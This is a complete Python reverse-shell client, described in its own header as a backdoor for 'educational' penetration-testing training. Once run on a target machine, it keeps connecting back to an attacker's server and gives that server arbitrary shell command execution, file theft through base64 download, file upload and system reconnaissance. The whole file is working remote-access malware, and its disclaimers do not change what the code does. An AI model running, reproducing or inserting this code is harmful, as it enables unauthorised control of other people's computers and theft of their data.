#!/usr/bin/env python3
"""
Reverse Shell Client (Backdoor)
Educational purposes only - for ethical hacking and penetration testing training

This script runs on the target machine and connects back to the attacker's server,
allowing remote command execution, file transfers, and system control.
"""

import socket
import json
import base64
import subprocess
import os
import sys
import time
import platform


class Client:
    def __init__(self, server_host, server_port):
        """
        Initialize the client with server connection details.
        server_host: IP address of the attacker's server
        server_port: Port number the server is listening on
        """
        self.server_host = server_host
        self.server_port = server_port
        self.connection = None
        self.current_dir = os.getcwd()
        
    def connect(self):
        """
        Establish connection to the server.
        Implements persistence by continuously retrying connection.
        """
        while True:
            try:
                # Create a socket object
                self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                
                # Connect to the server
                self.connection.connect((self.server_host, self.server_port))
                print(f"[+] Connected to server {self.server_host}:{self.server_port}")
                return True
                
            except Exception as e:
                print(f"[-] Connection failed: {e}")
                print("[*] Retrying in 5 seconds...")
                time.sleep(5)
                continue
                
    def reliable_send(self, data):
        """
        Send data to server using JSON serialization.
        Handles data encoding and transmission.
        """
        try:
            # Convert data to JSON and encode to bytes
            json_data = json.dumps(data).encode()
            self.connection.sendall(json_data)
        except Exception as e:
            print(f"[-] Error sending data: {e}")
            
    def reliable_receive(self):
        """
        Receive data from server using JSON deserialization.
        Handles fragmented data reception.
        """
        json_data = b""
        while True:
            try:
                # Receive data in chunks
                chunk = self.connection.recv(1024)
                if not chunk:
                    return None
                json_data += chunk
                # Attempt to parse JSON
                return json.loads(json_data.decode())
            except ValueError:
                # Incomplete JSON, continue receiving
                continue
            except Exception as e:
                print(f"[-] Error receiving data: {e}")
                return None
                
    def execute_system_command(self, command):
        """
        Execute a system command and return the output.
        command: String command to execute
        """
        try:
            # Execute command in the current working directory
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                cwd=self.current_dir
            )
            
            # Combine stdout and stderr
            output = result.stdout
            if result.stderr:
                output += result.stderr
                
            return output if output else "[+] Command executed successfully (no output)"
            
        except Exception as e:
            return f"[-] Error executing command: {str(e)}"
            
    def change_directory(self, path):
        """
        Change the current working directory.
        path: Target directory path
        """
        try:
            # Expand user home directory if ~ is used
            if path.startswith('~'):
                path = os.path.expanduser(path)
                
            # Change directory
            os.chdir(path)
            self.current_dir = os.getcwd()
            return f"[+] Changed directory to: {self.current_dir}"
            
        except FileNotFoundError:
            return f"[-] Directory not found: {path}"
        except PermissionError:
            return f"[-] Permission denied: {path}"
        except Exception as e:
            return f"[-] Error changing directory: {str(e)}"
            
    def read_file(self, path):
        """
        Read a file and return base64 encoded content.
        path: File path to read
        """
        try:
            # Expand user home directory
            if path.startswith('~'):
                path = os.path.expanduser(path)
                
            # Read file in binary mode
            with open(path, 'rb') as file:
                file_data = file.read()
                # Encode to base64 for safe transmission
                return base64.b64encode(file_data).decode()
                
        except FileNotFoundError:
            return f"[-] File not found: {path}"
        except PermissionError:
            return f"[-] Permission denied: {path}"
        except Exception as e:
            return f"[-] Error reading file: {str(e)}"
            
    def write_file(self, path, content):
        """
        Write base64 decoded content to a file.
        path: File path to write
        content: Base64 encoded file content
        """
        try:
            # Expand user home directory
            if path.startswith('~'):
                path = os.path.expanduser(path)
                
            # Decode base64 content
            file_data = base64.b64decode(content)
            
            # Write to file
            with open(path, 'wb') as file:
                file.write(file_data)
                
            return f"[+] Successfully saved file: {path}"
            
        except Exception as e:
            return f"[-] Error writing file: {str(e)}"
            
    def get_system_info(self):
        """
        Gather basic system information.
        """
        info = {
            'platform': platform.system(),
            'platform_release': platform.release(),
            'platform_version': platform.version(),
            'architecture': platform.machine(),
            'processor': platform.processor(),
            'hostname': socket.gethostname(),
            'username': os.getlogin() if hasattr(os, 'getlogin') else 'unknown',
            'current_dir': self.current_dir
        }
        return info
        
    def run(self):
        """
        Main loop to handle commands from server.
        Continuously receives and processes commands until exit.
        """
        # Send initial system information
        self.reliable_send({
            'status': 'connected',
            'system_info': self.get_system_info()
        })
        
        while True:
            try:
                # Receive command from server
                command_data = self.reliable_receive()
                
                if command_data is None:
                    print("[-] Connection lost")
                    break
                    
                command_type = command_data.get('command', '')
                args = command_data.get('args', '')
                data = command_data.get('data', '')
                
                # Handle exit command
                if command_type == 'exit':
                    print("[*] Exit command received")
                    self.reliable_send({'status': 'exiting'})
                    self.connection.close()
                    sys.exit(0)
                    
                # Handle directory change
                elif command_type == 'cd':
                    result = self.change_directory(args)
                    self.reliable_send(result)
                    
                # Handle file download (server requests file from client)
                elif command_type == 'download':
                    result = self.read_file(args)
                    self.reliable_send(result)
                    
                # Handle file upload (server sends file to client)
                elif command_type == 'upload':
                    result = self.write_file(args, data)
                    self.reliable_send(result)
                    
                # Handle system command execution
                elif command_type == 'exec':
                    result = self.execute_system_command(args)
                    self.reliable_send(result)
                    
                # Handle unknown commands
                else:
                    self.reliable_send(f"[-] Unknown command: {command_type}")
                    
            except Exception as e:
                print(f"[-] Error processing command: {e}")
                try:
                    self.reliable_send(f"[-] Error: {str(e)}")
                except:
                    pass
                continue
                
    def start(self):
        """
        Start the client with persistence.
        Automatically reconnects if connection is lost.
        """
        while True:
            try:
                if self.connect():
                    self.run()
                else:
                    continue
                    
            except KeyboardInterrupt:
                print("\n[*] Interrupted by user")
                sys.exit(0)
            except Exception as e:
                print(f"[-] Client error: {e}")
                print("[*] Reconnecting in 5 seconds...")
                time.sleep(5)
                continue


def main():
    """Main entry point for the client."""
    import argparse
    
    parser = argparse.ArgumentParser(
        description='Reverse Shell Client - Educational Use Only',
        epilog='WARNING: This tool is for educational and authorized testing purposes only!'
    )
    parser.add_argument(
        '-H', '--host',
        required=True,
        help='Server IP address to connect to'
    )
    parser.add_argument(
        '-p', '--port',
        type=int,
        default=4444,
        help='Server port (default: 4444)'
    )
    
    args = parser.parse_args()
    
    print("""
    ===========================================
       REVERSE SHELL CLIENT (EDUCATIONAL)
    ===========================================
    WARNING: For authorized testing only!
    Unauthorized access to systems is illegal.
    ===========================================
    """)
    
    client = Client(args.host, args.port)
    client.start()


if __name__ == '__main__':
    main()
